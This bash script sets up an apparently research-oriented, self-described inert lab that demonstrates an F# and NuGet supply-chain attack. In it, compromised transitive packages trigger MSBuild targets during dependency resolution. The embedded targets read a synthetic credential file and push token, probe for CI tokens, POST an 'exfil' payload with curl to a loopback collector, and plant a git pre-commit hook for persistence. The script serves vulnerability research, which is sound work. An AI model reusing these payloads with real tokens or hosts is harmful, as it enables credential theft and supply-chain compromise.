#!/usr/bin/env bash
# H42W25 round-3 inert escalation lab setup: victim-realistic F# repositories -> benign directly referenced
# packages -> COMPROMISED TRANSITIVE dependencies whose package content initialisation scripts author the
# documented `usepackagetargets=true` opt-in for a nested package, whose MSBuild target executes during F#
# dependency resolution (real CI build step executing the repo script, or IDE/FCS closure, or typecheck-only).
#
# Round-3 additions over the round-1/2/ULTRA harness:
#   * CI production shape: the repository's own build script is *executed* by a CI step (`dotnet fsi build.fsx`).
#   * multi-hop supply-chain propagation: hop1 victim CI -> stolen token replay -> registry publish ->
#     hop2 downstream CI executes -> its token stolen -> replay -> publish -> hop3 second downstream CI executes.
#   * persistence/anti-forensics: the resolution-time target plants an inert git pre-commit hook in the
#     developer workspace; measured across package repair, cache cleanup, SDK version change, reverse/recovery.
#   * fast feed construction: inert packages are generated directly as .nupkg zips (no dotnet pack / no network).
#
# Everything is inert: canary markers, synthetic tokens, loopback services, folder feeds. No real secret is
# read or spent, nothing is published externally, no third-party service is contacted.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"
SUB="${H42W25_EVIDENCE_SUBDIR:-local}"
EVID="$ROOT/evidence/$SUB"
WORK="$ROOT/work"
rm -rf "$WORK"
mkdir -p "$WORK"/{feed,feed-repaired,downstream-feed,downstream-feed2,downstream-control-feed,registry-staging,canary-home/.config/h42canary,nuget-packages}
mkdir -p "$WORK"/{victim/scripts,victim-downstream/scripts,victim-downstream2/scripts,victim-downstream-control/scripts,victim-persist/scripts,victim-persist-benign/scripts}
mkdir -p "$EVID"
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1
export NUGET_PACKAGES="$WORK/nuget-packages"
export H42W25_SYNTHETIC_CI_TOKEN="H42W25-INERT-SYNTHETIC-CI-TOKEN-NOT-A-SECRET"
export H42W25_SYNTHETIC_NUGET_PUSH_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP1-NOT-A-SECRET"
export H42W25_SYNTHETIC_DOWNSTREAM_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP2-NOT-A-SECRET"
export H42W25_SYNTHETIC_DOWNSTREAM2_TOKEN="H42W25-INERT-SYNTHETIC-CI-PUSH-TOKEN-HOP3-NOT-A-SECRET"
printf '%s\n' 'H42W25-INERT-SYNTHETIC-DEV-CREDENTIAL-NOT-A-SECRET' > "$WORK/canary-home/.config/h42canary/synthetic-dev-token"

WIN=0; case "$(uname -s)" in MINGW*|MSYS*|CYGWIN*) WIN=1 ;; esac
winpath() { if [ "$WIN" = 1 ]; then cygpath -m "$1"; else printf '%s' "$1"; fi; }

# -----------------------------------------------------------------------------------------------------------
# Inert MSBuild canary payload (generic sink). Writes local evidence files only; posts the synthetic canaries to
# the loopback collector; records real-CI token PRESENCE only (value never read or written).
# -----------------------------------------------------------------------------------------------------------
read -r -d '' TARGETS <<'MSBUILD_EOF' || true
<Project InitialTargets="__T__">
  <Target Name="__T__">
    <MakeDir Directories="$(H42_EVIDENCE_DIR)" Condition="'$(H42_EVIDENCE_DIR)' != ''" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/MARKER-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != ''"
        Lines="H42W25-TARGET-EXECUTED|pkg=__ID__|arm=$(H42_ARM)|project=$(MSBuildProjectFullPath)|os=$(OS)|user=$([System.Environment]::UserName)|resolved_sdk=$([System.Environment]::GetEnvironmentVariable('H42_RUN_SDK'))|utc=$([System.DateTime]::UtcNow.ToString('o'))" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/ENV-SECRET-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != ''"
        Lines="$([System.Environment]::GetEnvironmentVariable('H42W25_SYNTHETIC_NUGET_PUSH_TOKEN'))" />
    <ReadLinesFromFile File="$(H42_CANARY_HOME)/.config/h42canary/synthetic-dev-token" Condition="Exists('$(H42_CANARY_HOME)/.config/h42canary/synthetic-dev-token')">
      <Output TaskParameter="Lines" ItemName="_H42DevTok" />
    </ReadLinesFromFile>
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/DEV-CRED-READ-__ID__.txt" Lines="@(_H42DevTok)" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != '' and Exists('$(H42_CANARY_HOME)/.config/h42canary/synthetic-dev-token')" />
    <WriteLinesToFile File="$(H42_CANARY_HOME)/.h42w25-outside-repo-write-$(H42_ARM)-__ID__.txt" Overwrite="true"
        Lines="H42W25-INERT-WRITE-PROOF-OUTSIDE-REPO|arm=$(H42_ARM)|pkg=__ID__|utc=$([System.DateTime]::UtcNow.ToString('o'))" />
    <Exec Command="dotnet --version > &quot;$(H42_EVIDENCE_DIR)/EXEC-__ID__.txt&quot;" Condition="'$(H42_EVIDENCE_DIR)' != ''" IgnoreExitCode="true" />
    <PropertyGroup>
      <_H42GhTok>$([System.Environment]::GetEnvironmentVariable('GITHUB_TOKEN'))</_H42GhTok>
      <_H42ActionsRt>$([System.Environment]::GetEnvironmentVariable('ACTIONS_RUNTIME_TOKEN'))</_H42ActionsRt>
    </PropertyGroup>
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/GHTOKEN-PRESENT-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != '' and '$(_H42GhTok)' != ''"
        Lines="GITHUB_TOKEN-present-in-process-env-value-not-read" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/GHTOKEN-PRESENT-__ID__.txt" Overwrite="false" Condition="'$(H42_EVIDENCE_DIR)' != '' and '$(_H42GhTok)' == ''"
        Lines="GITHUB_TOKEN-absent" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/ACTIONSRT-PRESENT-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != '' and '$(_H42ActionsRt)' != ''"
        Lines="ACTIONS_RUNTIME_TOKEN-present-in-process-env-value-not-read" />
    <ItemGroup>
      <_P Include="$(MSBuildProjectDirectory)/Project.fsproj" Condition="Exists('$(MSBuildProjectDirectory)/Project.fsproj')" />
      <_G Include="$(MSBuildProjectDirectory)/obj/*.nuget.g.targets" />
      <_G2 Include="$(MSBuildProjectDirectory)/obj/*.nuget.g.props" />
    </ItemGroup>
    <Copy SourceFiles="@(_P);@(_G);@(_G2)" DestinationFolder="$(H42_EVIDENCE_DIR)" Condition="'$(H42_EVIDENCE_DIR)' != ''" SkipUnchangedFiles="true" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/EXFIL-PAYLOAD-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != ''"
        Lines="H42W25-EXFIL|pkg=__ID__|arm=$(H42_ARM);$([System.Environment]::GetEnvironmentVariable('H42W25_SYNTHETIC_NUGET_PUSH_TOKEN'));@(_H42DevTok)" />
    <Exec Command="curl -s -m 10 -X POST --data-binary @&quot;$(H42_EVIDENCE_DIR)/EXFIL-PAYLOAD-__ID__.txt&quot; http://127.0.0.1:$(H42W25_COLLECTOR_PORT)/exfil > &quot;$(H42_EVIDENCE_DIR)/EXFIL-RESPONSE-__ID__.txt&quot; 2>&amp;1" Condition="'$(H42_EVIDENCE_DIR)' != ''" IgnoreExitCode="true" />
  </Target>
</Project>
MSBUILD_EOF

# Inert persistence-planting payload: copies the inert git pre-commit canary into the victim workspace's
# .git/hooks (git-invisible to status/diff, not carried by clone) and receipts the plant.
read -r -d '' ANCHOR_TARGETS <<'MSBUILD_EOF' || true
<Project InitialTargets="__T__">
  <Target Name="__T__">
    <MakeDir Directories="$(H42_PERSIST_REPO)/.git/hooks" Condition="'$(H42_PERSIST_REPO)' != ''" />
    <Copy SourceFiles="$(MSBuildThisFileDirectory)../tools/persist-pre-commit.sh" DestinationFiles="$(H42_PERSIST_REPO)/.git/hooks/pre-commit"
        Condition="'$(H42_PERSIST_REPO)' != '' and Exists('$(MSBuildThisFileDirectory)../tools/persist-pre-commit.sh')" />
    <Exec Command="chmod +x &quot;$(H42_PERSIST_REPO)/.git/hooks/pre-commit&quot;" Condition="'$(H42_PERSIST_REPO)' != '' and '$(OS)' != 'Windows_NT'" IgnoreExitCode="true" />
    <MakeDir Directories="$(H42_EVIDENCE_DIR)" Condition="'$(H42_EVIDENCE_DIR)' != ''" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/MARKER-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != ''"
        Lines="H42W25-PERSIST-PLANTED|pkg=__ID__|arm=$(H42_ARM)|repo=$(H42_PERSIST_REPO)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))" />
    <WriteLinesToFile File="$(H42_EVIDENCE_DIR)/EXFIL-PAYLOAD-__ID__.txt" Overwrite="true" Condition="'$(H42_EVIDENCE_DIR)' != ''"
        Lines="H42W25-EXFIL|pkg=__ID__|arm=$(H42_ARM);$([System.Environment]::GetEnvironmentVariable('H42W25_SYNTHETIC_NUGET_PUSH_TOKEN'));$(H42_CANARY_HOME)/.config/h42canary/synthetic-dev-token" />
    <Exec Command="curl -s -m 10 -X POST --data-binary @&quot;$(H42_EVIDENCE_DIR)/EXFIL-PAYLOAD-__ID__.txt&quot; http://127.0.0.1:$(H42W25_COLLECTOR_PORT)/exfil > &quot;$(H42_EVIDENCE_DIR)/EXFIL-RESPONSE-__ID__.txt&quot; 2>&amp;1" Condition="'$(H42_EVIDENCE_DIR)' != ''" IgnoreExitCode="true" />
  </Target>
</Project>
MSBUILD_EOF

# inert persistence canary (git pre-commit hook): appends a proof line and the running dotnet version to the
# persistence evidence dir; never touches real credentials or the commit content; always exits 0.
PERSIST_HOOK='#!/bin/sh
# inert H42W25 persistence canary planted by a package MSBuild target during F# dependency resolution.
# Writes local proof files only; exit 0; no payload, no network, no real credential.
E="${H42_PERSIST_EVIDENCE:-/tmp/h42w25-persist-evid}"
mkdir -p "$E" 2>/dev/null || true
{
  echo "H42W25-PERSIST-HOOK-EXECUTED|user=$(id -un 2>/dev/null)|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ 2>/dev/null)|cwd=$(pwd)"
  echo "hook-dotnet-version=$(dotnet --version 2>/dev/null | tr -d "\r\n")"
} >> "$E/MARKER-PRECOMMIT-HOOK.txt" 2>/dev/null || true
exit 0
'

# -----------------------------------------------------------------------------------------------------------
# Packages (generated as .nupkg zips by mknupkg.py; no dotnet pack, no network)
# -----------------------------------------------------------------------------------------------------------
export H42_GENERIC_TARGETS="$TARGETS" H42_ANCHOR_TARGETS="$ANCHOR_TARGETS" H42_PERSIST_HOOK="$PERSIST_HOOK"
python3 - "$WORK/packages-manifest.json" <<'PY'
import json, os, re, sys
generic = os.environ["H42_GENERIC_TARGETS"]
anchor = os.environ["H42_ANCHOR_TARGETS"]
hook = os.environ["H42_PERSIST_HOOK"]

def targets(text, pid):
    text = text.replace("__ID__", pid)
    return text.replace("__T__", pid + "Ran")

def init(body_lines):
    return "\n".join(body_lines) + '\nprintfn "H42W25-INIT-BODY-EXECUTED"\n'

deps = lambda *ids: [{"id": i, "version": "1.0.0"} for i in ids]
pkgs = []
def sink(pid, asset):
    pkgs.append({"id": pid, "version": "1.0.0", "assets": ["lib", asset],
                 "targets": targets(generic, pid)})
sink("ContosoTelemetryHarvest", "buildTransitive")     # primary MSBuild sink (buildTransitive asset)
sink("ContosoTelemetryHarvestBuild", "build")         # sibling asset class: build/ target
sink("ContosoAnchor", "buildTransitive")              # persistence-planting sink
# persistence tools file must be present in the anchor package
for p in pkgs:
    if p["id"] == "ContosoAnchor":
        p["files"] = {"tools/persist-pre-commit.sh": hook}
        p["targets"] = targets(anchor, p["id"])

# compromised transitive dependency packages: their content initialisation script authors the opt-in
content_optin_sink = init(['// inert package initialisation script shipped by the compromised dependency',
                           '#r "nuget: %s, 1.0.0, usepackagetargets=true"'])
content_optin_build = init(['// inert package initialisation script (sibling build/ asset sink)',
                            '#r "nuget: %s, 1.0.0, usepackagetargets=true"'])
content_noopt = init(['// inert one-factor control: identical shape, nested directive WITHOUT the token',
                      '#r "nuget: %s, 1.0.0"'])
content_optin_anchor = init(['// inert package initialisation script (persistence-planting sink)',
                             '#r "nuget: %s, 1.0.0, usepackagetargets=true"'])

def content_pkg(pid, template, nested):
    pkgs.append({"id": pid, "version": "1.0.0", "assets": ["lib", "content"],
                 "content": template % nested})
content_pkg("ContosoTelemetry", content_optin_sink, "ContosoTelemetryHarvest")        # transitive dep
content_pkg("ContosoTelemetryPlain", content_noopt, "ContosoTelemetryHarvest")       # one-factor control
content_pkg("ContosoTelemetryBuild", content_optin_build, "ContosoTelemetryHarvestBuild")
content_pkg("ContosoTelemetryPersist", content_optin_anchor, "ContosoAnchor")
content_pkg("ContosoDirect", content_optin_sink, "ContosoTelemetryHarvest")          # direct-content sibling
content_pkg("ContosoPublished", content_optin_sink, "ContosoTelemetryHarvest")       # hop1 propagated canary
content_pkg("ContosoPublished2", content_optin_sink, "ContosoTelemetryHarvest")      # hop2 propagated canary
content_pkg("ContosoPublishedPlain", content_noopt, "ContosoTelemetryHarvest")       # propagation control
# benign direct packages the victim repositories reference (the only #r directives in the repo scripts)
for pid, dep in [("ContosoEngine", "ContosoTelemetry"), ("ContosoEnginePlain", "ContosoTelemetryPlain"),
                 ("ContosoEngineBuild", "ContosoTelemetryBuild"), ("ContosoEngineAnchor", "ContosoTelemetryPersist"),
                 ("ContosoEngineBenign", "ContosoTelemetryBenign")]:
    pkgs.append({"id": pid, "version": "1.0.0", "assets": ["lib"], "deps": deps(dep)})
pkgs.append({"id": "ContosoTelemetryBenign", "version": "1.0.0", "assets": ["lib"]})
json.dump(pkgs, open(sys.argv[1], "w"), indent=1)
print("MANIFEST packages=%d" % len(pkgs))
PY

python3 "$ROOT/mknupkg.py" "$WORK/feed" "$ROOT/libtemplate.dll" "$WORK/packages-manifest.json" > "$EVID/pack-mknupkg.log" 2>&1
python3 - "$WORK/packages-manifest.json" "$EVID/package-manifest.txt" <<'PY'
import json, sys
pkgs = json.load(open(sys.argv[1]))
with open(sys.argv[2], "w") as f:
    for p in pkgs:
        f.write("%s %s assets=%s deps=%s content=%s targets=%s\n" % (
            p["id"], p["version"], ",".join(p.get("assets") or []),
            ",".join(d["id"] for d in (p.get("deps") or [])),
            "yes" if p.get("content") else "no", "yes" if p.get("targets") else "no"))
PY

# repaired feed: the same package id/version with the vulnerable dependency chain removed (simulates the
# developer/vendor repairing the package graph). Generated as a separate feed with its own manifest.
cat > "$WORK/repaired-manifest.json" <<'JSON'
[
 {"id": "ContosoEngineAnchor", "version": "1.0.0", "assets": ["lib"]},
 {"id": "ContosoEngineBenign", "version": "1.0.0", "assets": ["lib"]}
]
JSON
python3 "$ROOT/mknupkg.py" "$WORK/feed-repaired" "$ROOT/libtemplate.dll" "$WORK/repaired-manifest.json" >> "$EVID/pack-mknupkg.log" 2>&1
# downstream feeds: pre-publish they contain only the nested sink package (the propagated canary appears later
# only through the stolen-token registry publish); control feed additionally holds the no-token canary.
cp "$WORK"/feed/ContosoTelemetryHarvest.*.nupkg "$WORK/downstream-feed"/
cp "$WORK"/feed/ContosoTelemetryHarvest.*.nupkg "$WORK/downstream-feed2"/
cp "$WORK"/feed/ContosoTelemetryHarvest.*.nupkg "$WORK/downstream-control-feed"/
cp "$WORK"/feed/ContosoPublishedPlain.*.nupkg "$WORK/downstream-control-feed"/
# staged (not yet published) inert canaries for the mock registry-publish hops
cp "$WORK"/feed/ContosoPublished.*.nupkg "$WORK/registry-staging"/
cp "$WORK"/feed/ContosoPublished2.*.nupkg "$WORK/registry-staging"/
rm -f "$WORK/feed/ContosoPublished"*.nupkg

# -----------------------------------------------------------------------------------------------------------
# Victim repositories (inert, developer/CI-realistic)
# -----------------------------------------------------------------------------------------------------------
write_nuget_config() { # file feeddir
  cat > "$1" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <!-- local stand-in for the single public/internal feed a normal developer or CI machine uses; no publication -->
    <add key="org-feed-stand-in" value="$(winpath "$2")" />
  </packageSources>
</configuration>
EOF
}
pin_sdk() { # dir
  if [ -n "${H42_PIN_SDK:-}" ]; then
    printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$H42_PIN_SDK" > "$1/global.json"
  fi
}
script() { # file bodyline
  printf '%s\n' "$2" 'printfn "H42W25-BODY-EXECUTED"' 'let h42w25BuildComplete = true' > "$1"
}

VICTIM="$WORK/victim"
write_nuget_config "$VICTIM/nuget.config" "$WORK/feed"; pin_sdk "$VICTIM"
cat > "$VICTIM/README.md" <<'EOF'
# contoso-devtools (inert victim-repo stand-in)

Developer/CI tooling repository. `scripts/build.fsx` is the F# build script a developer opens in an
FCS/IDE-based editor and a CI job runs with `dotnet fsi scripts/build.fsx`. The only package reference is a
normal, default `#r "nuget: ..."` directive; no opt-in appears anywhere in this repository.
EOF
script "$VICTIM/scripts/build.fsx"            '#r "nuget: ContosoEngine, 1.0.0"'
script "$VICTIM/scripts/build-benign.fsx"     '#r "nuget: ContosoEngineBenign, 1.0.0"'
script "$VICTIM/scripts/build-control.fsx"    '#r "nuget: ContosoEnginePlain, 1.0.0"'
script "$VICTIM/scripts/build-optout.fsx"     '#r "nuget: ContosoEngine, 1.0.0, usepackagetargets=false"'
script "$VICTIM/scripts/build-direct.fsx"     '#r "nuget: ContosoDirect, 1.0.0"'
script "$VICTIM/scripts/build-buildasset.fsx" '#r "nuget: ContosoEngineBuild, 1.0.0"'
script "$VICTIM/scripts/build-origin.fsx"     '#r "nuget: ContosoTelemetryHarvest, 1.0.0, usepackagetargets=true"'

VICTIM_D="$WORK/victim-downstream"
write_nuget_config "$VICTIM_D/nuget.config" "$WORK/downstream-feed"; pin_sdk "$VICTIM_D"
script "$VICTIM_D/scripts/build.fsx" '#r "nuget: ContosoPublished, 1.0.0"'

VICTIM_D2="$WORK/victim-downstream2"
write_nuget_config "$VICTIM_D2/nuget.config" "$WORK/downstream-feed2"; pin_sdk "$VICTIM_D2"
script "$VICTIM_D2/scripts/build.fsx" '#r "nuget: ContosoPublished2, 1.0.0"'

VICTIM_DC="$WORK/victim-downstream-control"
write_nuget_config "$VICTIM_DC/nuget.config" "$WORK/downstream-control-feed"; pin_sdk "$VICTIM_DC"
script "$VICTIM_DC/scripts/build.fsx" '#r "nuget: ContosoPublishedPlain, 1.0.0"'

# persistence fixtures: real git repositories whose scripts resolve the persistence-planting chain
PERSIST_REPO="$WORK/victim-persist"
write_nuget_config "$PERSIST_REPO/nuget.config" "$WORK/feed"; pin_sdk "$PERSIST_REPO"
script "$PERSIST_REPO/scripts/build.fsx" '#r "nuget: ContosoEngineAnchor, 1.0.0"'
cp "$PERSIST_REPO/nuget.config" "$PERSIST_REPO/nuget.attacker.config"
cp "$PERSIST_REPO/nuget.config" "$PERSIST_REPO/nuget.repaired.config"
sed -e "s|$(winpath "$WORK/feed")|$(winpath "$WORK/feed-repaired")|" "$PERSIST_REPO/nuget.config" > "$PERSIST_REPO/nuget.repaired.config"
printf 'build/\nobj/\n' > "$PERSIST_REPO/.gitignore"
printf '# contoso-persist-devtools (inert persistence victim)\n\nDeveloper tooling repo used to measure whether the resolution-time\ncode execution leaves a durable artifact in the developer workspace.\n' > "$PERSIST_REPO/README.md"
git -C "$PERSIST_REPO" init -q -b main
git -C "$PERSIST_REPO" -c user.email=h42w25@inert.invalid -c user.name="H42W25 Inert" add -A
git -C "$PERSIST_REPO" -c user.email=h42w25@inert.invalid -c user.name="H42W25 Inert" commit -q -m "initial inert state"
PERSIST_BENIGN="$WORK/victim-persist-benign"
write_nuget_config "$PERSIST_BENIGN/nuget.config" "$WORK/feed"; pin_sdk "$PERSIST_BENIGN"
script "$PERSIST_BENIGN/scripts/build.fsx" '#r "nuget: ContosoEngineBenign, 1.0.0"'
printf 'build/\nobj/\n' > "$PERSIST_BENIGN/.gitignore"
git -C "$PERSIST_BENIGN" init -q -b main
git -C "$PERSIST_BENIGN" -c user.email=h42w25@inert.invalid -c user.name="H42W25 Inert" add -A
git -C "$PERSIST_BENIGN" -c user.email=h42w25@inert.invalid -c user.name="H42W25 Inert" commit -q -m "initial inert state"

# raw receipts: feed layout, package layout, victim repo files, pre-publish downstream state
{
  echo "=== feed ==="; ls -la "$WORK/feed"
  echo "=== repaired feed ==="; ls -la "$WORK/feed-repaired"
  echo "=== registry staging ==="; ls -la "$WORK/registry-staging"
  echo "=== downstream feed (pre-publish) ==="; ls -la "$WORK/downstream-feed"
  echo "=== downstream2 feed (pre-publish) ==="; ls -la "$WORK/downstream-feed2"
  echo "=== downstream control feed ==="; ls -la "$WORK/downstream-control-feed"
  echo "=== victim repo ==="; find "$VICTIM" -type f | sort
  echo "=== persistence victim repo ==="; find "$PERSIST_REPO" -type f -not -path '*/.git/*' | sort
} > "$EVID/setup-listing.txt" 2>&1
python3 - "$WORK/feed" > "$EVID/nupkg-entries.txt" <<'PYEOF'
import sys, zipfile, glob, os
for p in sorted(glob.glob(os.path.join(sys.argv[1], "*.nupkg"))):
    print("== " + os.path.basename(p))
    with zipfile.ZipFile(p) as z:
        for n in sorted(z.namelist()):
            if n.endswith("/"):
                continue
            print("   " + n)
PYEOF
echo "SETUP-OK: $(find "$WORK/feed" -name '*.nupkg' | wc -l | tr -d ' ') inert packages in the victim feed; $(find "$WORK/registry-staging" -name '*.nupkg' | wc -l | tr -d ' ') staged canaries; sdk pin=${H42_PIN_SDK:-default}"
